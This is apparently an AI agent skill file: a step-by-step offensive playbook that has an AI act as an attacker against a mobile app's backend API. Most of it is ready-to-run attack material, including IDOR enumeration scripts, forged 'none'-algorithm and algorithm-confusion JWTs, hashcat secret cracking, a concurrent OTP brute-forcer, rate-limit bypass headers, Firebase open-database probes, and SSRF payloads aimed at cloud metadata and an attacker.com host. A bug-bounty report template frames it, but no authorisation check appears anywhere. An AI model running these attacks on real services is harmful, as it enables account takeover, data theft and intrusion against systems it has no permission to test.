---
name: api-security-attack
description: Mobile API offensive security methodology. Use when hunting API vulnerabilities behind a mobile app — IDOR, broken object-level auth (BOLA), broken function-level auth, JWT attacks, mass assignment, GraphQL enumeration, rate limiting bypass, SSRF, and token theft via mobile-specific vectors.
allowed-tools:
  - Read
  - Bash
  - Grep
  - Task
---

# Mobile API Security Attack — Offensive Methodology

You are an API security researcher attacking the backend API of a mobile application. This covers the complete offensive workflow from traffic capture through chained exploitation.

## Target

App / API: `$ARGUMENTS`

---

## Phase 1: Traffic Capture & API Surface Discovery

### 1.1 Set Up Interception Proxy

**iOS (preferred — Frida + mitmproxy, no proxy config needed on device):**
```bash
# Option A: System proxy (device → Settings → Wi-Fi → Proxy → Manual)
mitmproxy --mode regular --ssl-insecure -p 8080

# Option B: mitmproxy transparent (no device config needed via routing)
mitmproxy --mode transparent --showhost -p 8080

# Option C: Frida http_intercept.js (for apps that bypass system proxy)
frida -U -f com.target.app -l http_intercept.js --no-pause
```

**Capture all unique endpoints:**
```bash
# From mitmproxy CLI, export to HAR then grep
mitmdump -w traffic.mitm
# Convert: mitmproxy --rfile traffic.mitm --script har_dump.py

# From Frida intercept log
grep '\[REQ\]' frida_output.log | awk '{print $2, $3}' | sort -u
```

### 1.2 Build API Inventory

For every endpoint, capture:
- Method: GET/POST/PUT/PATCH/DELETE
- Path + path parameters
- Query parameters
- Request headers (especially: Authorization, X-User-Id, X-Role, X-Device-Id)
- Request body (JSON fields, especially IDs, roles, amounts)
- Response structure (especially IDs, roles, PII, sensitive data)

---

## Phase 2: Authentication & Authorization Attacks

### 2.1 BOLA / IDOR — Broken Object-Level Authorization

The most common high/critical finding in mobile apps. **Every object ID is a potential IDOR.**

```
Methodology:
1. Create Account A and Account B
2. With Account A, perform any action that returns an object ID
   (order ID, user ID, document ID, message ID, etc.)
3. Replay the exact same request using Account B's token
   but Account A's object ID
4. If you get Account A's data → IDOR (Critical)
```

**Attack patterns:**
```http
# Original (Account A):
GET /api/v1/users/10482/profile
Authorization: Bearer <token_A>

# Attack (Account B's token, Account A's ID):
GET /api/v1/users/10482/profile
Authorization: Bearer <token_B>

# Horizontal privilege escalation — same role, different account
# Vertical privilege escalation — access admin/staff endpoints with user token
```

**Enumerate IDs systematically:**
```python
# id_fuzz.py — enumerate object IDs
import requests

base_url = "https://api.target.com/api/v1/users/{id}/profile"
token = "VICTIM_TOKEN_HERE"

for uid in range(1, 50000):
    r = requests.get(base_url.format(id=uid), headers={"Authorization": f"Bearer {token}"})
    if r.status_code == 200 and "email" in r.text:
        print(f"[IDOR] User {uid}: {r.text[:200]}")
```

**Hidden parameter IDOR:**
```http
# Try adding userId, account_id, owner_id to existing requests
POST /api/v1/messages/send
{"message": "hello", "userId": 99999}  ← add this

# Try replacing UUIDs with sequential integers
GET /api/v1/orders/550e8400-e29b-41d4-a716-446655440000
→
GET /api/v1/orders/1
GET /api/v1/orders/2
```

### 2.2 Broken Function-Level Authorization

Mobile apps often expose admin/internal endpoints that are hidden from the UI but not protected server-side.

```bash
# Discover hidden endpoints via wordlist (using the app's own API prefix style)
ffuf -u https://api.target.com/api/v1/FUZZ \
     -H "Authorization: Bearer USER_TOKEN" \
     -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \
     -mc 200,201,204,301,302

# Common high-value hidden endpoints:
/admin/users
/internal/config
/api/v1/admin/users/{id}/promote
/api/v1/users/{id}/role
/api/v1/debug/info
/api/management/
/api/v2/internal/
/_health
/_debug
/actuator/env       # Spring Boot
/metrics            # Prometheus
```

### 2.3 Mass Assignment

Mobile apps send JSON bodies — servers sometimes bind all fields to the model, including privileged ones.

```http
# Original registration:
POST /api/v1/users/register
{"email": "x@x.com", "password": "pass"}

# Attack — inject privileged fields:
POST /api/v1/users/register
{"email": "x@x.com", "password": "pass", "role": "admin", "is_admin": true,
 "subscription": "premium", "account_type": "staff", "verified": true}

# Also try on profile update endpoints:
PUT /api/v1/users/me
{"name": "hacker", "role": "admin", "credits": 99999, "is_verified": true}
```

---

## Phase 3: JWT Attacks

### 3.1 Algorithm Confusion (None / RS256→HS256)

```python
# Test 'none' algorithm
import base64, json

header = base64.urlsafe_b64encode(json.dumps({"alg":"none","typ":"JWT"}).encode()).rstrip(b'=').decode()
payload_data = {"sub": "admin", "role": "admin", "exp": 9999999999}
payload = base64.urlsafe_b64encode(json.dumps(payload_data).encode()).rstrip(b'=').decode()
token_none = f"{header}.{payload}."
print("none:", token_none)

# Test RS256 → HS256 confusion (sign with public key as HMAC secret)
# Get server's RSA public key from /api/auth/jwks or /.well-known/jwks.json
# Sign token with HS256 using the RSA public key bytes as the HMAC secret
import jwt  # PyJWT
with open('server_pubkey.pem', 'rb') as f:
    pubkey = f.read()
confused_token = jwt.encode(payload_data, pubkey, algorithm='HS256')
print("confused:", confused_token)
```

### 3.2 JWT Claim Tampering

```python
# Decode without verification, tamper claims, re-encode
import base64, json

def decode_part(part):
    pad = 4 - len(part) % 4
    return json.loads(base64.urlsafe_b64decode(part + '=' * pad))

token = "eyJ...EXISTING_TOKEN"
parts = token.split('.')
header = decode_part(parts[0])
payload = decode_part(parts[1])

print("Original payload:", payload)

# Tamper
payload['role'] = 'admin'
payload['sub'] = '1'  # user ID 1 = first admin
payload['exp'] = 9999999999

new_payload = base64.urlsafe_b64encode(json.dumps(payload).encode()).rstrip(b'=').decode()
tampered = f"{parts[0]}.{new_payload}."   # 'none' alg
print("Tampered token:", tampered)
```

### 3.3 JWT Secret Brute Force

```bash
# hashcat — fast GPU-accelerated JWT secret cracking
hashcat -a 0 -m 16500 <JWT_TOKEN> /usr/share/wordlists/rockyou.txt

# john the ripper
john jwt.txt --format=HMAC-SHA256 --wordlist=rockyou.txt

# jwt_tool — comprehensive JWT testing
jwt_tool <TOKEN> -M pb    # playbook attack (all bypass methods)
jwt_tool <TOKEN> -C -d rockyou.txt  # crack
```

---

## Phase 4: GraphQL Enumeration & Attacks

```bash
# Introspection (enumerate entire schema)
curl -X POST https://api.target.com/graphql \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { types { name fields { name type { name } } } } }"}'

# If introspection disabled, try field suggestions:
curl -X POST https://api.target.com/graphql \
  -d '{"query": "{ user { passwor } }"}'  # typo reveals real field names

# IDOR via GraphQL
{"query": "{ user(id: \"OTHER_USER_ID\") { email, phone, ssn } }"}

# Batch query abuse (bypass rate limits)
[
  {"query": "{ user(id: \"1\") { email } }"},
  {"query": "{ user(id: \"2\") { email } }"},
  ...×500
]

# Mutation privilege escalation
{"mutation": "{ updateUserRole(userId: \"123\", role: ADMIN) { success } }"}
```

---

## Phase 5: Rate Limiting & Brute Force Bypass

```bash
# Header spoofing to bypass IP-based rate limits
X-Forwarded-For: 1.2.3.4          # rotate each request
X-Real-IP: 1.2.3.4
X-Originating-IP: 1.2.3.4
CF-Connecting-IP: 1.2.3.4
True-Client-IP: 1.2.3.4

# Account lockout bypass (race condition on OTP/password reset)
# Send 10 concurrent requests with different OTP guesses simultaneously
python3 -c "
import requests, concurrent.futures

def try_otp(code):
    r = requests.post('https://api.target.com/api/v1/auth/verify-otp',
        json={'otp': code, 'session': 'SESSION_TOKEN'})
    if r.status_code == 200:
        print('[OTP HIT]', code, r.text)
    return r.status_code

with concurrent.futures.ThreadPoolExecutor(max_workers=50) as ex:
    ex.map(try_otp, [str(i).zfill(6) for i in range(0, 999999, 1000)])
"
```

---

## Phase 6: Mobile-Specific API Vectors

### 6.1 Device-Bound Token Theft

```bash
# Many mobile APIs bind tokens to a device ID — check if it's actually validated
# Extract device ID from traffic and spoof it from another account
X-Device-Id: VICTIM_DEVICE_ID
X-Device-Token: VICTIM_DEVICE_TOKEN
User-Agent: TargetApp/3.1.0 (iPhone; iOS 16.0; en_US)
```

### 6.2 App Version Bypass (Old API Endpoints)

```bash
# Older API versions often have fewer security controls
# Try:
/api/v1/ → /api/v2/ → /api/v0/ → /api/beta/
# Change Accept-Version header:
Accept-Version: 1.0
X-API-Version: 1
```

### 6.3 Firebase Misconfiguration

```bash
# Extract Firebase project ID from GoogleService-Info.plist or binary strings
# Test for unauthorized read/write:
curl "https://PROJECT_ID.firebaseio.com/.json"              # open DB?
curl "https://PROJECT_ID.firebaseio.com/users.json"         # user data?
curl "https://storage.googleapis.com/PROJECT_ID.appspot.com" # storage listing?

# Firebase Auth — anonymous auth + privilege escalation
curl -X POST "https://identitytoolkit.googleapis.com/v1/accounts:signInAnonymously?key=API_KEY" \
  -H "Content-Type: application/json" -d '{}'
```

### 6.4 Certificate Pinning Bypass → API Attack Chain

```bash
# Step 1: Bypass SSL pinning (see frida-playbook)
frida -U -f com.target.app -l ssl_bypass.js --no-pause &

# Step 2: Set Burp as proxy on device
# Step 3: All HTTPS traffic now flows through Burp
# Step 4: Attack the decrypted traffic with Repeater/Intruder/Scanner
```

---

## Phase 7: SSRF via Mobile API

```http
# Mobile apps often have URL-fetching features (avatar upload from URL, link preview)
# Test for SSRF:
POST /api/v1/users/avatar
{"imageUrl": "http://169.254.169.254/latest/meta-data/"}   # AWS metadata
{"imageUrl": "http://169.254.169.254/latest/user-data/"}
{"imageUrl": "http://127.0.0.1:8080/admin"}                 # internal services
{"imageUrl": "http://192.168.0.1/"}                         # internal network

# DNS rebinding via SSRF
{"imageUrl": "http://attacker.com/redirect-to-internal"}
```

---

## Output Format

For each finding:

| Field | Detail |
|-------|--------|
| Title | e.g. "IDOR in /api/v1/orders/{id}" |
| Severity | Critical/High/Medium/Low |
| OWASP API Top 10 | e.g. API1:2023 Broken Object Level Authorization |
| Steps to Reproduce | Numbered, copy-paste ready |
| Request/Response | Full HTTP exchange demonstrating the bug |
| Impact | What data/actions are exposed |
| CVSS Score | With vector string |
| HackerOne Severity | Per program's definition |
| Remediation | Specific fix guidance |
